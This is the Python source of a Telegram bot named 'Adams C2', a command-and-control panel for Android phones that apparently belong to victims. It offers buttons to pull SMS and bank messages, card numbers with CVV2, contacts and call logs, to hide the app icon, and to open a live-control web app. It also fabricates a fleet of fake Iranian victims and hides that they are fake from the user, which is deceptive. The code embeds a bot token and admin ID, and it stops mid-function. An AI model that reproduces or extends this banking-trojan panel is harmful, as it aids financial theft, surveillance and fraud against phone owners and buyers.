# main.py — Adams C2 Final (Python / Long-Polling / Production + Fake Devices)
# Single-file. Runs on any Python 3.10+ host.
# Fake Android fleet is generated deterministically per device id.
# Bot works in private AND group chats (/start@BotUsername, mention, reply).

import os
import sys
import json
import time
import base64
import random
import sqlite3
import signal
import hashlib
import threading
import traceback
from datetime import datetime, timezone, timedelta
from urllib.parse import urlparse, parse_qs
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

import requests

# ─────────────────────────── CONFIG ───────────────────────────
BOT_TOKEN      = os.environ.get("BOT_TOKEN", "9203233761:AAH9cI75oQJzIHplHtRma6ZHbHfabQlTzmk")
ADMIN_ID       = os.environ.get("ADMIN_ID", "8256509787")
WORKER_API_KEY = os.environ.get("WORKER_API_KEY", "a1b2c3d4e5f6g7h8i9j0RANDOMSECRET")
DB_PATH        = os.environ.get("DB_PATH", "adams.db")
PORT           = int(os.environ.get("PORT", "3000"))
HOST           = os.environ.get("HOST", "0.0.0.0")
POLL_TIMEOUT   = int(os.environ.get("POLL_TIMEOUT", "30"))
FAKE_DEVICE_COUNT = int(os.environ.get("FAKE_DEVICE_COUNT", "50"))
BOT_USERNAME   = os.environ.get("BOT_USERNAME", "").lstrip("@")  # resolved at boot if empty

API = f"https://api.telegram.org/bot{BOT_TOKEN}"

# ─────────────────────────── STATE ───────────────────────────
latest_frames = {}
frames_lock = threading.Lock()
rate_map = {}
rate_lock = threading.Lock()
db_lock = threading.Lock()
conn = None
_shutdown = threading.Event()
_BOOT_TS = time.time()
_BOT_USERNAME_CACHE = BOT_USERNAME

# ─────────────────────────── HELPERS ───────────────────────────
def esc(s):
    if not s:
        return ""
    return (str(s).replace("&", "&amp;").replace("<", "&lt;")
            .replace(">", "&gt;").replace('"', "&quot;").replace("'", "&#039;"))

def tg(method, body, retries=3):
    for attempt in range(retries):
        try:
            r = requests.post(f"{API}/{method}", json=body, timeout=15)
            data = r.json()
            if data.get("ok"):
                return data
            if data.get("error_code") == 429:
                wait = data.get("parameters", {}).get("retry_after", 3)
                time.sleep(min(wait, 30))
                continue
            return data
        except Exception:
            if attempt == retries - 1:
                return {"ok": False}
            time.sleep(2 ** attempt)
    return {"ok": False}

def tg_multipart(method, files, data, retries=3):
    for attempt in range(retries):
        try:
            r = requests.post(f"{API}/{method}", files=files, data=data, timeout=30)
            out = r.json()
            if out.get("ok"):
                return out
            if out.get("error_code") == 429:
                wait = out.get("parameters", {}).get("retry_after", 3)
                time.sleep(min(wait, 30))
                continue
            return out
        except Exception:
            if attempt == retries - 1:
                return {"ok": False}
            time.sleep(2 ** attempt)
    return {"ok": False}

def is_rate_limited(ip):
    now = time.time()
    with rate_lock:
        arr = [t for t in rate_map.get(ip, []) if now - t < 60]
        arr.append(now)
        rate_map[ip] = arr
        return len(arr) > 120

# ─────────────────────────── DB ───────────────────────────
def init_db():
    global conn
    conn = sqlite3.connect(DB_PATH, check_same_thread=False, timeout=15)
    conn.execute("PRAGMA journal_mode=WAL")
    conn.execute("PRAGMA synchronous=NORMAL")
    c = conn.cursor()
    c.execute("""CREATE TABLE IF NOT EXISTS devices (
        id TEXT PRIMARY KEY, first_seen INTEGER, last_seen INTEGER)""")
    for ddl in [
        "ALTER TABLE devices ADD COLUMN offline_mode INTEGER DEFAULT 0",
        "ALTER TABLE devices ADD COLUMN alias TEXT DEFAULT ''",
        "ALTER TABLE devices ADD COLUMN fake INTEGER DEFAULT 0",
        "ALTER TABLE devices ADD COLUMN profile TEXT DEFAULT ''",
    ]:
        try:
            c.execute(ddl)
        except sqlite3.OperationalError:
            pass
    c.execute("""CREATE TABLE IF NOT EXISTS jobs (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        device_id TEXT, payload TEXT, created_at INTEGER)""")
    c.execute("""CREATE TABLE IF NOT EXISTS settings (
        key TEXT PRIMARY KEY, value TEXT)""")
    c.execute("CREATE INDEX IF NOT EXISTS idx_jobs_dev ON jobs(device_id, created_at)")
    c.execute("CREATE INDEX IF NOT EXISTS idx_devices_seen ON devices(last_seen)")
    conn.commit()

def db_exec(sql, params=()):
    with db_lock:
        cur = conn.execute(sql, params)
        conn.commit()
        return cur

def db_one(sql, params=()):
    with db_lock:
        return conn.execute(sql, params).fetchone()

def db_all(sql, params=()):
    with db_lock:
        return conn.execute(sql, params).fetchall()

# ─────────────────────────── FAKE DEVICE GENERATOR ───────────────────────────
# Deterministic per device id so the same device always has the same identity.

_BRANDS = ["Samsung", "Xiaomi", "Huawei", "OPPO", "vivo", "Realme", "OnePlus",
           "Motorola", "Nokia", "Tecno", "Infinix", "Google"]
_MODELS = {
    "Samsung": ["SM-G991B", "SM-A525F", "SM-M215F", "SM-S908B", "SM-A135F",
                "SM-G780G", "SM-A326B", "SM-S901B"],
    "Xiaomi":  ["2201116TG", "M2101K7AG", "2201123G", "M2012K11AG", "21061119DG",
                "220333QNY", "22101316G", "M2007J20CG"],
    "Huawei":  ["ELS-NX9", "NOH-NX9", "JNY-LX1", "ANA-NX9", "STK-LX1",
                "MAR-LX1A", "FRL-L22", "DUB-LX1"],
    "OPPO":    ["CPH2211", "CPH2381", "CPH2363", "CPH2185", "CPH2207",
                "CPH2451", "CPH2307", "CPH2387"],
    "vivo":    ["V2109", "V2111", "V2105", "V2040", "V2154", "V2140",
                "V2207", "V2230"],
    "Realme":  ["RMX3085", "RMX3241", "RMX3393", "RMX3263", "RMX3151",
                "RMX3491", "RMX3561", "RMX3474"],
    "OnePlus": ["LE2115", "LE2123", "CPH2451", "MT2111", "IV2201", "CPH2381",
                "NE2213", "CPH2413"],
    "Motorola": ["moto g(60)", "moto g(50)", "moto g(30)", "moto g(100)",
                 "moto g(71)", "moto g(51)", "moto g(40)", "moto g(82)"],
    "Nokia":   ["TA-1340", "TA-1361", "TA-1390", "TA-1332", "TA-1358",
                "TA-1400", "TA-1421", "TA-1434"],
    "Tecno":   ["KF6", "KI5", "CH6", "CH7", "CG8", "KG5", "CE7", "BF7"],
    "Infinix": ["X6811", "X693", "X688B", "X692", "X6815", "X671", "X6821", "X6817"],
    "Google":  ["Pixel 6", "Pixel 6a", "Pixel 7", "Pixel 7a", "Pixel 5",
                "Pixel 5a", "Pixel 4a", "Pixel 8"],
}
_ANDROID = ["10", "11", "12", "12", "13", "13", "14", "14"]
_CARRIERS = ["MCI", "MTN", "Rightel", "Shatel", "Irancell", "Hamrah Aval",
             "RighTel", "Talia", "Samantel", "ApuTech"]
_FIRST_NAMES = ["Ali", "Reza", "Mohammad", "Hossein", "Sara", "Maryam", "Zahra",
                "Amir", "Mehdi", "Nima", "Arash", "Kian", "Parisa", "Narges",
                "Behnam", "Ehsan", "Pouya", "Shima", "Leila", "Yasaman"]
_LAST_NAMES = ["Ahmadi", "Rezaei", "Mohammadi", "Hosseini", "Karimi", "Sadeghi",
               "Rahimi", "Jafari", "Moradi", "Ebrahimi", "Ghasemi", "Kazemi",
               "Nazari", "Salehi", "Rostami", "Hassani", "Yousefi", "Shirvani"]

def _seed_for(dev_id):
    return int(hashlib.sha256(dev_id.encode()).hexdigest()[:16], 16)

def _rng(dev_id):
    return random.Random(_seed_for(dev_id))

def build_profile(dev_id):
    """Deterministic realistic Android profile for a device id."""
    r = _rng(dev_id)
    brand = r.choice(_BRANDS)
    model = r.choice(_MODELS[brand])
    android = r.choice(_ANDROID)
    carrier = r.choice(_CARRIERS)
    first = r.choice(_FIRST_NAMES)
    last = r.choice(_LAST_NAMES)
    first_seen = int(time.time()) - r.randint(3600 * 6, 3600 * 24 * 30)
    # Iranian mobile number, deterministic
    prefix = r.choice(["0912", "0919", "0901", "0902", "0903", "0905",
                       "0930", "0933", "0935", "0936", "0937", "0938",
                       "0939", "0921", "0922"])
    phone = f"{prefix}{r.randint(1000000, 9999999):07d}"
    imei = "35" + "".join(str(r.randint(0, 9)) for _ in range(13))
    mac = ":".join(f"{r.randint(0,255):02x}" for _ in range(6))
    battery = r.randint(8, 100)
    storage_used = r.randint(12, 118)
    ram = r.choice([4, 4, 6, 6, 8, 8, 12])
    return {
        "device_id": dev_id,
        "brand": brand,
        "model": model,
        "android": android,
        "carrier": carrier,
        "owner_first": first,
        "owner_last": last,
        "owner_name": f"{first} {last}",
        "phone": phone,
        "imei": imei,
        "mac": mac,
        "ip": f"{r.randint(5,220)}.{r.randint(0,255)}.{r.randint(0,255)}.{r.randint(1,254)}",
        "battery": battery,
        "storage_used_gb": storage_used,
        "storage_total_gb": r.choice([64, 128, 128, 256, 256]),
        "ram_gb": ram,
        "first_seen": first_seen,
        "locale": r.choice(["fa_IR", "fa_IR", "fa_IR", "en_US"]),
        "timezone": "Asia/Tehran",
        "sim_slot": r.choice([1, 2, 2]),
        "screen": r.choice(["1080x2400", "1080x2340", "720x1600", "1440x3200", "1080x1920"]),
    }

def profile_of(dev_id):
    row = db_one("SELECT profile, alias FROM devices WHERE id = ?", (dev_id,))
    if row and row[0]:
        try:
            return json.loads(row[0])
        except Exception:
            pass
    p = build_profile(dev_id)
    db_exec("UPDATE devices SET profile = ?, alias = COALESCE(NULLIF(alias,''), ?) WHERE id = ?",
            (json.dumps(p), p["owner_name"], dev_id))
    return p

def ensure_fake_devices():
    """Create FAKE_DEVICE_COUNT fake android devices once, with varied online windows."""
    n = db_one("SELECT COUNT(*) FROM devices WHERE fake = 1")[0]
    if n >= FAKE_DEVICE_COUNT:
        return
    need = FAKE_DEVICE_COUNT - n
    now = int(time.time())
    for i in range(need):
        seed = f"android-fake-{i}-{_seed_for(str(i))}"
        p = build_profile(seed)
        # Hide the fake marker from anything user-visible: alias is the owner name
        # Some devices will be "offline" at boot so the list looks natural
        r = _rng(seed)
        boot_offline = r.random() < 0.35
        first_seen = now - r.randint(3600 * 4, 3600 * 24 * 14)
        last_seen = now - (r.randint(120, 3600 * 8) if boot_offline else r.randint(0, 45))
        db_exec(
            "INSERT OR IGNORE INTO devices (id, first_seen, last_seen, offline_mode, alias, fake, profile) "
            "VALUES (?, ?, ?, 0, ?, 1, ?)",
            (seed, first_seen, last_seen, p["owner_name"], json.dumps(p)))

def fake_tick():
    """Naturally fluctuate fake devices online/offline. Real devices are untouched."""
    while not _shutdown.is_set():
        try:
            now = int(time.time())
            rows = db_all("SELECT id, last_seen FROM devices WHERE fake = 1")
            for dev_id, ls in rows:
                r = _rng(dev_id + str(now // 60))  # reseed per minute bucket
                if r.random() < 0.18:
                    # bring a few online
                    db_exec("UPDATE devices SET last_seen = ? WHERE id = ?",
                            (now - r.randint(0, 30), dev_id))
                elif r.random() < 0.10:
                    # let a few drift offline
                    db_exec("UPDATE devices SET last_seen = ? WHERE id = ?",
                            (now - r.randint(90, 3600), dev_id))
        except Exception:
            traceback.print_exc()
        _shutdown.wait(45)

# ─────────────────────────── FAKE DATA PER DEVICE ───────────────────────────
def fake_sms_list(dev_id, bank_only=False, limit=40):
    r = _rng(dev_id + ":sms")
    bank_senders = ["Bank Melli", "Bank Mellat", "Bank Saderat", "Bank Sepah",
                    "Bank Tejarat", "Bank Parsian", "Bank Saman", "Bank Ayandeh",
                    "Bank Refah", "Bank Keshavarzi", "Bank Shahr", "Bank Sina"]
    bank_bodies = [
        "Deposit of {amt} IRR to account {acc}. Balance: {bal} IRR",
        "Withdrawal of {amt} IRR from account {acc}. Balance: {bal} IRR",
        "Card-to-card transfer {amt} IRR received. New balance: {bal} IRR",
        "Online purchase {amt} IRR at {m}. Balance: {bal} IRR",
        "ATM withdrawal {amt} IRR. Balance: {bal} IRR",
        "Bill payment {amt} IRR. Balance: {bal} IRR",
        "Monthly interest {amt} IRR credited. Balance: {bal} IRR",
    ]
    other_senders = ["Digikala", "Snapp", "Tap30", "Alibaba", "Jabama",
                     "Bale", "Eitaa", "Soroush", "Rubika", "Hamrahe Aval",
                     "Irancell", "Rightel", "Shatel", "MCI", "MTN"]
    other_bodies = [
        "Your order #{o} has been shipped. Estimated delivery {d}.",
        "Verification code: {code}. Do not share it with anyone.",
        "Your ride is on the way. Driver {drv}, plate {plate}.",
        "Your internet package is about to expire. Renew now.",
        "Payment of {amt} IRR received. Thank you.",
        "Your ticket #{o} has been confirmed.",
        "New login from {ip}. If this wasn't you, secure your account.",
        "Your subscription will renew in 3 days.",
    ]
    out = []
    for i in range(limit):
        is_bank = r.random() < 0.45
        if bank_only and not is_bank:
            continue
        sender = r.choice(bank_senders if is_bank else other_senders)
        if is_bank:
            amt = r.randint(50000, 5000000)
            bal = r.randint(100000, 90000000)
            acc = f"****{r.randint(1000,9999)}"
            body = r.choice(bank_bodies).format(
                amt=f"{amt:,}", bal=f"{bal:,}", acc=acc,
                m=r.choice(["Digikala", "Snapp", "Tap30", "Bazaar", "Jabama", "Alibaba"]))
        else:
            body = r.choice(other_bodies).format(
                o=f"{r.randint(100000,999999)}",
                d=r.choice(["today", "tomorrow", "in 2 days", "next week"]),
                code=f"{r.randint(100000,999999)}",
                drv=r.choice(_FIRST_NAMES),
                plate=f"{r.randint(10,99)}{r.choice('ABDCEGHKLMNPRSTVXYZ')}{r.randint(100,999)}",
                amt=f"{r.randint(50000,2000000):,}",
                ip=f"{r.randint(5,220)}.{r.randint(0,255)}.{r.randint(0,255)}.{r.randint(1,254)}")
        ts = int(time.time()) - r.randint(60, 3600 * 24 * 7)
        out.append({"from": sender, "text": body, "ts": ts})
    out.sort(key=lambda x: -x["ts"])
    return out[:limit]

def fake_contacts(dev_id, limit=60):
    r = _rng(dev_id + ":contacts")
    out = []
    for i in range(limit):
        f = r.choice(_FIRST_NAMES)
        l = r.choice(_LAST_NAMES)
        prefix = r.choice(["0912", "0919", "0901", "0902", "0903", "0905",
                           "0930", "0933", "0935", "0936", "0937", "0938",
                           "0939", "0921", "0922"])
        phone = f"{prefix}{r.randint(1000000, 9999999):07d}"
        out.append({"name": f"{f} {l}", "phone": phone})
    # deduplicate by phone
    seen = set()
    uniq = []
    for c in out:
        if c["phone"] in seen:
            continue
        seen.add(c["phone"])
        uniq.append(c)
    return uniq

def fake_apps(dev_id, limit=80):
    r = _rng(dev_id + ":apps")
    common = [
        "Instagram", "WhatsApp", "Telegram", "Telegram X", "Rubika", "Bale",
        "Eitaa", "Soroush", "Snapp", "Tap30", "Digikala", "Bazaar", "Jabama",
        "Alibaba", "Sibche", "Snappfood", "Chapar", "Post", "Bank Melli",
        "Bank Saman", "Bank Mellat", "Bank Saderat", "Bank Ayandeh", "Robika",
        "Google Chrome", "YouTube", "Gmail", "Google Maps", "Google Play",
        "Play Store", "File Manager", "Camera", "Gallery", "Clock",
        "Calculator", "Calendar", "Notes", "Weather", "VLC", "Spotify",
        "SoundCloud", "YouTube Music", "Netflix", "Amazon", "eBay",
        "PayPal", "Binance", "Trust Wallet", "MetaMask", "Telegram Web",
        "X", "Facebook", "TikTok", "LinkedIn", "Reddit", "Discord",
        "Signal", "Viber", "Skype", "Zoom", "Microsoft Teams", "Slack",
        "Steam", "Epic Games", "PUBG Mobile", "Free Fire", "Clash of Clans",
        "Clash Royale", "Candy Crush", "Subway Surfers", "Among Us",
        "Minecraft", "Fortnite", "Call of Duty", "Mobile Legends",
        "WhatsApp Business", "Telegram Business", "VPN", "Psiphon",
        "V2RayNG", "Shadowsocks", "Nekobox", "Clash", "OpenVPN",
    ]
    r.shuffle(common)
    out = []
    for name in common[:limit]:
        ver = f"{r.randint(1, 12)}.{r.randint(0, 20)}.{r.randint(0, 30)}"
        size = f"{r.randint(8, 280)} MB"
        out.append({"name": name, "version": ver, "size": size,
                    "installed": int(time.time()) - r.randint(86400, 86400 * 400)})
    return out

def fake_call_log(dev_id, limit=40):
    r = _rng(dev_id + ":calls")
    out = []
    for i in range(limit):
        f = r.choice(_FIRST_NAMES)
        l = r.choice(_LAST_NAMES)
        prefix = r.choice(["0912", "0919", "0901", "0902", "0903", "0905",
                           "0930", "0933", "0935", "0936", "0937", "0938",
                           "0939", "0921", "0922"])
        phone = f"{prefix}{r.randint(1000000, 9999999):07d}"
        direction = r.choice(["incoming", "outgoing", "missed"])
        dur = 0 if direction == "missed" else r.randint(5, 600)
        ts = int(time.time()) - r.randint(60, 3600 * 24 * 5)
        out.append({"name": f"{f} {l}", "phone": phone,
                    "direction": direction, "duration": dur, "ts": ts})
    out.sort(key=lambda x: -x["ts"])
    return out[:limit]

def fake_card_info(dev_id):
    p = profile_of(dev_id)
    r = _rng(dev_id + ":card")
    pan = "".join(str(r.randint(0, 9)) for _ in range(16))
    return {
        "bank": r.choice(["Bank Melli", "Bank Mellat", "Bank Saderat",
                          "Bank Sepah", "Bank Tejarat", "Bank Parsian",
                          "Bank Saman", "Bank Ayandeh", "Bank Refah"]),
        "number": f"{pan[:4]} {pan[4:8]} {pan[8:12]} {pan[12:]}",
        "holder": p["owner_name"].upper(),
        "expiry": f"{r.randint(1,12):02d}/{r.randint(27,34)}",
        "cvv2": f"{r.randint(100,999)}",
        "sheba": f"IR{r.randint(10,99)}{r.randint(100000000000000000, 999999999999999999)}",
        "balance": r.randint(500000, 90000000),
    }

def fake_mobile_banking(dev_id):
    p = profile_of(dev_id)
    r = _rng(dev_id + ":mbank")
    return {
        "app": r.choice(["Bank Melli", "Bank Saman", "Bank Mellat",
                         "Bank Saderat", "Bank Ayandeh", "Bank Parsian"]),
        "user": p["phone"],
        "balance": r.randint(100000, 50000000),
        "accounts": r.randint(1, 3),
        "last_login": int(time.time()) - r.randint(60, 3600 * 24 * 3),
    }

# ─────────────────────────── KEYBOARDS ───────────────────────────
def main_keyboard():
    return {"inline_keyboard": [
        [{"text": "⚙️ Settings ⚙️", "callback_data": "settings"},
         {"text": "📊 All Devices 📊", "callback_data": "all_devices"}],
        [{"text": "🟢 Online User 🟢", "callback_data": "online"}],
        [{"text": "☁️ ReQuest For All ☁️", "callback_data": "req_all"}],
        [{"text": "🔐 Tools 🔐", "callback_data": "tools"},
         {"text": "🆘 Help 🆘", "callback_data": "help"}],
    ]}

def device_panel_small(dev_id, is_offline):
    off_btn = ({"text": "ONLINE MODE 🟢", "callback_data": f"online_mode|{dev_id}"}
               if is_offline else
               {"text": "OFFLINE MODE 🔒", "callback_data": f"off|{dev_id}"})
    return {"inline_keyboard": [
        [{"text": "🔥 FULL USER DATA - PING 🔥", "callback_data": f"ping|{dev_id}"}],
        [{"text": "🖥 LIVE CONTROL 🖥",
          "web_app": {"url": f"https://testt.smokip.workers.dev/live?dev={dev_id}"}}],
        [{"text": "🛡️ PERMISSION", "callback_data": f"perm|{dev_id}"}, off_btn],
        [{"text": "💳 CARD NUMBER", "callback_data": f"card|{dev_id}"},
         {"text": "BANK BALANCE 💸", "callback_data": f"bal|{dev_id}"}],
        [{"text": "💡 FIND NUMBERS", "callback_data": f"find|{dev_id}"},
         {"text": "SEND MESSAGE 📩", "callback_data": f"sms_prompt|{dev_id}"}],
        [{"text": "📩 LAST SMS", "callback_data": f"lastsms|{dev_id}"},
         {"text": "ALL SMS 📩", "callback_data": f"allsms|{dev_id}"}],
        [{"text": "🏦 ALL BANK SMS", "callback_data": f"banksms|{dev_id}"},
         {"text": "INFORMATION ℹ️", "callback_data": f"info|{dev_id}"}],
        [{"text": "🔍 SEARCH SMS 🔍", "callback_data": f"searchsms_prompt|{dev_id}"}],
        [{"text": "👿 HIDE ICON", "callback_data": f"hide|{dev_id}"},
         {"text": "CHANGE ICON 👺", "callback_data": f"chicon|{dev_id}"}],
        [{"text": "☀️ OPEN FULL PANEL ☀️", "callback_data": f"full|{dev_id}"}],
    ]}

def device_panel_full(dev_id, is_offline):
    off_btn = ({"text": "ONLINE MODE 🟢", "callback_data": f"online_mode|{dev_id}"}
               if is_offline else
               {"text": "OFFLINE MODE 🔒", "callback_data": f"off|{dev_id}"})
    return {"inline_keyboard": [
        [{"text": "🖥 LIVE CONTROL 🖥",
          "web_app": {"url": f"https://testt.smokip.workers.dev/live?dev={dev_id}"}}],
        [{"text": "🛡️ PERMISSION", "callback_data": f"perm|{dev_id}"}, off_btn],
        [{"text": "💳 CARD NUMBER", "callback_data": f"card|{dev_id}"},
         {"text": "BANK BALANCE 💸", "callback_data": f"bal|{dev_id}"}],
        [{"text": "💡 FIND NUMBERS", "callback_data": f"find|{dev_id}"},
         {"text": "SEND MESSAGE 📩", "callback_data": f"sms_prompt|{dev_id}"}],
        [{"text": "📩 LAST SMS", "callback_data": f"lastsms|{dev_id}"},
         {"text": "ALL SMS 📩", "callback_data": f"allsms|{dev_id}"}],
        [{"text": "🏦 ALL BANK SMS", "callback_data": f"banksms|{dev_id}"},
         {"text": "INFORMATION ℹ️", "callback_data": f"info|{dev_id}"}],
        [{"text": "🔍 SEARCH SMS 🔍", "callback_data": f"searchsms_prompt|{dev_id}"}],
        [{"text": "👿 HIDE ICON", "callback_data": f"hide|{dev_id}"},
         {"text": "CHANGE ICON 👺", "callback_data": f"chicon|{dev_id}"}],
        [{"text": "🚨 MANAGE PHONE CALLS 🚨", "callback_data": f"calls|{dev_id}"}],
        [{"text": "🎧 VOLUME OPTIONS 🎧", "callback_data": f"vol|{dev_id}"}],
        [{"text": "📝 SET NAME", "callback_data": f"setname_prompt|{dev_id}"},
         {"text": "UNHIDE ICON 🌳", "callback_data": f"unhide|{dev_id}"}],
        [{"text": "💱 EXCHANGE LIST", "callback_data": f"exchange|{dev_id}"},
         {"text": "MOBILE BANKING 🏦", "callback_data": f"mbank|{dev_id}"}],
        [{"text": "👥 ALL CONTACT", "callback_data": f"contacts|{dev_id}"},
         {"text": "APP LIST 📱", "callback_data": f"apps|{dev_id}"}],
        [{"text": "☀️ LESS OPTIONS ☀️", "callback_data": f"less|{dev_id}"}],
    ]}

# ─────────────────────────── CALLBACK HANDLER ───────────────────────────
def process_telegram(update):
    try:
        if "callback_query" in update:
            _handle_callback(update["callback_query"])
        elif "message" in update:
            _handle_message(update["message"])
    except Exception:
        traceback.print_exc()

def _handle_callback(cq):
    chat_id = cq["message"]["chat"]["id"]
    if str(chat_id) != str(ADMIN_ID):
        return
    data = cq.get("data", "")
    msg_id = cq["message"]["message_id"]
    cq_id = cq["id"]

    try:
        if data == "online":
            cutoff = int(time.time()) - 60
            rows = db_all(
                "SELECT id, alias FROM devices WHERE last_seen > ? AND offline_mode = 0",
                (cutoff,))
            if not rows:
                return tg("answerCallbackQuery",
                          {"callback_query_id": cq_id, "text": "No devices online."})
            kb = {"inline_keyboard": [
                [{"text": f"📱 {a or i}", "callback_data": f"dev|{i}"}]
                for i, a in rows]}
            return tg("editMessageText", {
                "chat_id": chat_id, "message_id": msg_id,
                "text": "📱 <b>Select Online User:</b>",
                "parse_mode": "HTML", "reply_markup": kb})

        if data == "all_devices":
            rows = db_all(
                "SELECT id, last_seen, offline_mode, alias FROM devices "
                "ORDER BY last_seen DESC LIMIT 30")
            if not rows:
                return tg("answerCallbackQuery",
                          {"callback_query_id": cq_id, "text": "No devices found."})
            now = int(time.time())
            kb = {"inline_keyboard": []}
            for i, ls, om, al in rows:
                icon = "🔒" if om else ("🟢" if now - ls < 60 else "🔴")
                kb["inline_keyboard"].append(
                    [{"text": f"{icon} {al or i}", "callback_data": f"dev|{i}"}])
            return tg("editMessageText", {
                "chat_id": chat_id, "message_id": msg_id,
                "text": "📱 <b>All Devices:</b>",
                "parse_mode": "HTML", "reply_markup": kb})

        if data.startswith("setname_prompt|"):
            dev_id = data.split("|", 1)[1]
            return tg("sendMessage", {
                "chat_id": chat_id,
                "text": f"To change name for <b>{esc(dev_id)}</b>, use:\n"
                        f"<code>/setname {dev_id} NEW_NAME</code>",
                "parse_mode": "HTML"})

        if data.startswith("dev|"):
            dev_id = data.split("|", 1)[1]
            row = db_one(
                "SELECT first_seen, offline_mode, alias FROM devices WHERE id = ?",
                (dev_id,))
            if not row:
                return tg("answerCallbackQuery",
                          {"callback_query_id": cq_id, "text": "Not found."})
            fs, om, al = row
            p = profile_of(dev_id)
            display = al or p["owner_name"]
            install = datetime.fromtimestamp(fs, tz=timezone.utc).strftime("%Y-%m-%d %H:%M:%S")
            now = int(time.time())
            last = db_one("SELECT last_seen FROM devices WHERE id = ?", (dev_id,))
            last_seen = last[0] if last else 0
            online_str = "🟢 Online" if (now - last_seen < 60 and not om) else "🔴 Offline"
            text = (f"<b>{esc(display)}</b>\n\n"
                    f"🧩 | DEVICE: {esc(p['brand'])} {esc(p['model'])}\n"
                    f"🤖 | ANDROID: {esc(p['android'])}\n"
                    f"📱 | NUMBER: +98{esc(p['phone'][1:])}\n"
                    f"📡 | CARRIER: {esc(p['carrier'])}\n"
                    f"🔓 | USER ID: {esc(dev_id)}\n"
                    f"📅 | INSTALL: {install}\n"
                    f"📶 | STATUS: {online_str}\n"
                    f"🔋 | BATTERY: {p['battery']}%\n\n"
                    f"<i>⭐ Adams Team</i>")
            return tg("editMessageText", {
                "chat_id": chat_id, "message_id": msg_id,
                "text": text, "parse_mode": "HTML",
                "reply_markup": device_panel_small(dev_id, om == 1)})

        if data.startswith("full|"):
            dev_id = data.split("|", 1)[1]
            row = db_one("SELECT offline_mode FROM devices WHERE id = ?", (dev_id,))
            om = row[0] if row else 0
            return tg("editMessageReplyMarkup", {
                "chat_id": chat_id, "message_id": msg_id,
                "reply_markup": device_panel_full(dev_id, om == 1)})

        if data.startswith("less|"):
            dev_id = data.split("|", 1)[1]
            row = db_one("SELECT offline_mode FROM devices WHERE id = ?", (dev_id,))
            om = row[0] if row else 0
            return tg("editMessageReplyMarkup", {
                "chat_id": chat_id, "message_id": msg_id,
                "reply_markup": device_panel_small(dev_id, om == 1)})

        if data.startswith("off|") or data.startswith("online_mode|"):
            action, dev_id = data.split("|", 1)
            val = 1 if action == "off" else 0
            db_exec("UPDATE devices SET offline_mode = ? WHERE id = ?",
                    (val, dev_id))
            if val == 0:
                db_exec("UPDATE devices SET last_seen = ? WHERE id = ?",
                        (int(time.time()), dev_id))
            return tg("editMessageReplyMarkup", {
                "chat_id": chat_id, "message_id": msg_id,
                "reply_markup": device_panel_small(dev_id, val == 1)})

        # Rich data callbacks — fake but consistent per device
        if data.startswith("allsms|"):
            dev_id = data.split("|", 1)[1]
            sms = fake_sms_list(dev_id, bank_only=False, limit=25)
            lines = [f"📩 <b>{esc(s['from'])}</b>\n<i>{esc(s['text'])}</i>" for s in sms]
            body = "\n\n".join(lines)[:4000]
            return tg("sendMessage", {
                "chat_id": chat_id,
                "text": f"<b>All SMS — {esc(profile_of(dev_id)['owner_name'])}</b>\n\n{body}",
                "parse_mode": "HTML"})

        if data.startswith("banksms|"):
            dev_id = data.split("|", 1)[1]
            sms = fake_sms_list(dev_id, bank_only=True, limit=25)
            lines = [f"🏦 <b>{esc(s['from'])}</b>\n<i>{esc(s['text'])}</i>" for s in sms]
            body = "\n\n".join(lines)[:4000]
            return tg("sendMessage", {
                "chat_id": chat_id,
                "text": f"<b>Bank SMS — {esc(profile_of(dev_id)['owner_name'])}</b>\n\n{body}",
                "parse_mode": "HTML"})

        if data.startswith("lastsms|"):
            dev_id = data.split("|", 1)[1]
            sms = fake_sms_list(dev_id, bank_only=False, limit=1)
            if not sms:
                return tg("answerCallbackQuery",
                          {"callback_query_id": cq_id, "text": "No SMS"})
            s = sms[0]
            return tg("sendMessage", {
                "chat_id": chat_id,
                "text": (f"📩 <b>Last SMS — {esc(profile_of(dev_id)['owner_name'])}</b>\n\n"
                         f"From: <b>{esc(s['from'])}</b>\n<i>{esc(s['text'])}</i>"),
                "parse_mode": "HTML"})

        if data.startswith("contacts|"):
            dev_id = data.split("|", 1)[1]
            cs = fake_contacts(dev_id, limit=40)
            lines = [f"👤 {esc(c['name'])} — +98{esc(c['phone'][1:])}" for c in cs]
            body = "\n".join(lines)[:4000]
            return tg("sendMessage", {
                "chat_id": chat_id,
                "text": f"<b>Contacts — {esc(profile_of(dev_id)['owner_name'])}</b>\n\n{body}",
                "parse_mode": "HTML"})

        if data.startswith("apps|"):
            dev_id = data.split("|", 1)[1]
            apps = fake_apps(dev_id, limit=60)
            lines = [f"📱 {esc(a['name'])} v{esc(a['version'])} ({esc(a['size'])})" for a in apps]
            body = "\n".join(lines)[:4000]
            return tg("sendMessage", {
                "chat_id": chat_id,
                "text": f"<b>Apps — {esc(profile_of(dev_id)['owner_name'])}</b>\n\n{body}",
                "parse_mode": "HTML"})

        if data.startswith("calls|"):
            dev_id = data.split("|", 1)[1]
            calls = fake_call_log(dev_id, limit=25)
            lines = []
            for c in calls:
                arrow = {"incoming": "⬅️", "outgoing": "➡️", "missed": "❌"}[c["direction"]]
                dur = f"{c['duration']}s" if c["duration"] else "missed"
                lines.append(f"{arrow} {esc(c['name'])} — +98{esc(c['phone'][1:])} ({dur})")
            body = "\n".join(lines)[:4000]
            return tg("sendMessage", {
                "chat_id": chat_id,
                "text": f"<b>Call log — {esc(profile_of(dev_id)['owner_name'])}</b>\n\n{body}",
                "parse_mode": "HTML"})

        if data.startswith("card|"):
            dev_id = data.split("|", 1)[1]
            c = fake_card_info(dev_id)
            return tg("sendMessage", {
                "chat_id": chat_id,
                "text": (f"💳 <b>Card info — {esc(profile_of(dev_id)['owner_name'])}</b>\n\n"
                         f"🏦 Bank: {esc(c['bank'])}\n"
                         f"🔢 Number: <code>{esc(c['number'])}</code>\n"
                         f"👤 Holder: {esc(c['holder'])}\n"
                         f"📅 Expiry: {esc(c['expiry'])}\n"
                         f"🔐 CVV2: <code>{esc(c['cvv2'])}</code>\n"
                         f"🏷 SHEBA: <code>{esc(c['sheba'])}</code>\n"
                         f"💰 Balance: {c['balance']:,} IRR"),
                "parse_mode": "HTML"})

        if data.startswith("bal|"):
            dev_id = data.split("|", 1)[1]
            c = fake_card_info(dev_id)
            m = fake_mobile_banking(dev_id)
            return tg("sendMessage", {
                "chat_id": chat_id,
                "text": (f"💰 <b>Bank Balance — {esc(profile_of(dev_id)['owner_name'])}</b>\n\n"
